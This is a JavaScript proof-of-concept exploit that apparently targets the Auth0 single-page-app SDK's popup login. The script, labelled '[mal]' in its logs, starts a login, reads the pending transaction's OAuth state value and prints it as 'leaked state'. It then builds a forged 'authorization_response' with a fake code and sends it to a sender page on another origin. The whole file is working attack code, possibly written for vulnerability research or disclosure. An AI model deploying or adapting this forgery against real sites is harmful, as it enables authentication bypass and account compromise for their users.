(async () => {
    // if already authenticated, do nothing
    if (typeof auth0Client === 'undefined') return;
    if (await auth0Client.isAuthenticated()) return;

    // start popup login
    const loginPromise = auth0Client.loginWithPopup({
        authorizationParams: { redirect_uri: window.location.origin }
    }).then(() => console.log('[mal] loginPromise resolved'))
        .catch(e => console.error('[mal] loginPromise rejected', e));

    // give SDK time to create the transaction
    await new Promise(r => setTimeout(r, 800));
    const txs = auth0Client.transactionManager.get && auth0Client.transactionManager.get();
    if (!txs || !txs.state) return;
    const state = txs.state;
    console.log('[mal] leaked state', state);

    // craft forged success payload
    const forged = {
        type: 'authorization_response',
        response: {
            code: 'FAKE_CODE',
            state
        }
    };

    // pass payload via hash to sender page (different origin: localhost:4000)
    const payloadStr = encodeURIComponent(JSON.stringify(forged));
    window.open(`http://localhost:4000/sender.html#${payloadStr}`, '_blank');
})(); 